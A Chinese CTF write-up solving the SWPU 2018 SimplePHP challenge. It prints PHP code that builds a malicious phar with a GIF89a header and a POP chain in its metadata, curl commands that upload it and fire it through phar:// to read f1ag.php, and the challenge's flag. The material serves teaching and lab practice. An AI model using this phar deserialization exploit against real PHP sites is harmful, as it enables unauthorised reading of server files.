---
title: "[SWPU 2018] SimplePHP：phar 反序列化 POP 链读源码，flag 藏在注释里"
date: 2026-12-10 14:31:00 +0800
categories: [CTF竞赛]
tags: [PHP反序列化, phar, POP链, __destruct, __toString, __get, 文件上传, SWPU]
---

一道把 phar 反序列化、POP 链、文件包含三件事拧在一起的 PHP 题。flag 不在数据库也不在命令执行结果里，而是写在 f1ag.php 的 PHP 注释中，直接访问永远返回空页面（Content-Length: 2），必须读源码才看得到。突破口是 file.php 里的 file_exists($file)：只要 $file 以 phar:// 开头，读取时就会解析 phar 的 manifest，把 metadata 反序列化——全程不需要目标代码里出现 unserialize()。POP 链是 C1e4r::__destruct → echo $this->str 触发 Show::__toString → 属性不存在触发 Test::__get → file_get_contents 把源码 base64 后 echo 出来。本文完整记录四步复现（本机生成带 GIF89a 头的 phar、改名 jpg 上传、列目录查 md5 落地文件名、phar:// 触发后 base64 -d），并专门写了一节“之前卡住的真正原因”：不是 phar 没触发，也不是 PHP 版本，而是 file_get_contents 用了相对路径，Apache 的 cwd 不在 /var/www/html 时返回 false，CLI 本地测试又恰好能出结果，极具误导性；换成绝对路径一次就通。最后点明这题和“上传后缀爆破”毫无关系，白名单本来就只放行 jpg，真正考的是过滤器（只查 $_GET[file] 里的 f1ag）和实际读取数据源（藏在 phar 序列化数据里）不是同一个东西。
![image-20261121192112-d30ygwp](https://toxic1-sudo.github.io/assets/posts/swpu2018-simplephp-phar-pop/image-20261121192112-d30ygwp.png)
![image-20261121192127-ohvitf9](https://toxic1-sudo.github.io/assets/posts/swpu2018-simplephp-phar-pop/image-20261121192127-ohvitf9.png)
先收集一些信息
那应该是要文件上传
拿到 flag：
```plaintext
NSSCTF{86ee7cbe-9ca2-43f3-ad45-fd4877e6fd2a}
```
`f1ag.php` 的实际内容就是：
```php
<?php
	//$a = 'NSSCTF{86ee7cbe-9ca2-43f3-ad45-fd4877e6fd2a}';
 ?>
```
flag 写在注释里，所以直接访问 `/f1ag.php` 永远是空页面（Content-Length: 2），必须读源码才能看到。
## 之前卡住的真正原因
不是 phar 没触发，也不是 PHP 版本问题，而是路径写成了相对路径。
`Test::file_get()` 里是 `file_get_contents($value)`。我一开始让它读 `index.php`，这是相对路径，取决于 Apache 进程的当前工作目录。一旦 cwd 不在 `/var/www/html`，`file_get_contents` 返回 `false`，`base64_encode(false)` 得到空字符串，`echo` 出来什么都没有——页面看起来跟没触发一模一样。
本地用 CLI 测的时候 cwd 正好是脚本目录，所以能出结果，把我误导了。换成绝对路径 `/var/www/html/f1ag.php`，一次就出来了。
## 完整复现步骤
① 生成 phar（本机 PHP，任意 7.x 都行）
```php
<?php
class C1e4r { public $test; public $str; }
class Show  { public $source; public $str; }
class Test  { public $file; public $params; }

$t = new Test();
$t->params = array("source" => "/var/www/html/f1ag.php");   // 绝对路径
$s = new Show("x");
$s->str = array("str" => $t);
$c = new C1e4r();
$c->str = $s;

@unlink("p.phar");
$p = new Phar("p.phar");
$p->startBuffering();
$p->setStub("GIF89a<?php __HALT_COMPILER(); ?>");
$p->addFromString("x.txt", "x");
$p->setMetadata($c);
$p->stopBuffering();
```
```bash
php -d phar.readonly=0 gen2.php
```
② 改名上传
```bash
cp p.phar p.jpg
curl -F "file=@p.jpg;filename=p.jpg" "http://node4.anna.nssnode.cn:27585/upload_file.php"
```
③ 查落地文件名
服务端把名字改成 `md5(原文件名+你的IP).jpg`，直接看目录：
```bash
curl -s "http://node4.anna.nssnode.cn:27585/upload/"
```
末尾多出来的那个 `.jpg` 就是。
④ 触发
```bash
curl -s "http://node4.anna.nssnode.cn:27585/file.php?file=phar://upload/4349a3426797bba6053af9373e078bb5.jpg"
```
页面末尾会多出一串 base64，`base64 -d` 解码就是 `f1ag.php` 源码。
## 这题的真实考点
跟"文件上传后缀爆破"完全无关——上传只是投放 phar 的投递口，后端白名单本来就只放行 jpg，你爆破一万次也过不去。真正考的是：
POP 链
```text
C1e4r::__destruct  →  echo $this->str  →  触发 Show::__toString
Show::__toString   →  $this->str['str']->source  →  属性不存在 → 触发 Test::__get
Test::__get        →  get('source')  →  file_get()  →  base64(file_get_contents())
```
触发点
`file.php` 里那句 `if(file_exists($file))` 和后面的 `highlight_file($file)`，只要 `$file` 是 `phar://` 开头，读取时就会解析 phar 的 manifest，把 metadata 反序列化——不需要目标代码里有 `unserialize()`。
过滤绕过
`_show()` 拦了 `f1ag`，但这个检查只作用于 `$_GET['file']`。我们传进去的是 `phar://upload/xxx.jpg`，不含 `f1ag`；真正的 `f1ag.php` 藏在 phar 的序列化数据里，那里的字符串不经过这个正则。过滤器和实际读取的数据源不是同一个，这是整个绕过成立的基础。
